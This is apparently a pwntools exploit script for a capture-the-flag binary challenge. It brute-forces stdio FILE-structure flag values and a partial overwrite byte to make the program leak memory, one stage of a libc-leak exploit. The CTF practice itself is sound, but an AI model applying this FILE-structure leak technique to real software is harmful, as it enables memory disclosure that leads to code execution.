from pwn import *

elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

# Let's test payloads with flags 0xfbad1800, 0xfbad2887, 0xfbad1887, etc.
# and different lengths (e.g. 33 bytes, 34 bytes, 40 bytes)

flags_list = [0xfbad1800, 0xfbad2887, 0xfbad1887, 0xfbad2008, 0xfbad8000]

for fl in flags_list:
    for wb_byte in [b"\x00", b"\x80", b"\x40", b"\xc0", b"\x5c"]:
        p = process([loader, '--library-path', libc_dir, elf.path])
        p.recvuntil(b": ")
        payload = p32(fl) + p32(0) + p64(0)*3 + wb_byte
        p.sendline(payload)
        try:
            res = p.recv(timeout=1)
            if len(res) > 175:
                print(f"[+] SUCCESS! flag={hex(fl)}, wb={repr(wb_byte)}, len={len(res)}")
                print("Leaked bytes sample:", repr(res[175:220]))
            else:
                pass
        except Exception as e:
            pass
        p.close()
